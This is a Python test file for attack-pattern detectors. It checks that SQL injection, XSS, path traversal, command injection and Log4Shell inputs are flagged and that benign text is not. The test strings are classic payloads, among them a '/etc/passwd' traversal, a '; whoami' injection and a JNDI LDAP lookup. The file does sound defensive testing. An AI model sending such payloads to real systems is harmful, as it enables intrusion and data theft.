from detectors.command_injection import detect_command_injection
from detectors.log4shell import detect_log4shell
from detectors.path_traversal import detect_path_traversal
from detectors.sql_injection import detect_sql_injection
from detectors.xss import detect_xss


def test_sql_injection_detection():
    text = "admin' OR 1=1--"

    findings = detect_sql_injection(text)

    assert len(findings) >= 1


def test_xss_detection():
    text = "<script>alert(1)</script>"

    findings = detect_xss(text)

    assert len(findings) >= 1


def test_path_traversal_detection():
    text = "../../../../etc/passwd"

    findings = detect_path_traversal(text)

    assert len(findings) >= 1


def test_command_injection_detection():
    text = "example.com; whoami"

    findings = detect_command_injection(text)

    assert len(findings) >= 1


def test_log4shell_detection():
    text = "${jndi:ldap://example.invalid/test}"

    findings = detect_log4shell(text)

    assert len(findings) >= 1


def test_benign_text():
    text = "normal product search request"

    assert detect_sql_injection(text) == []
    assert detect_xss(text) == []
    assert detect_path_traversal(text) == []
    assert detect_command_injection(text) == []
    assert detect_log4shell(text) == []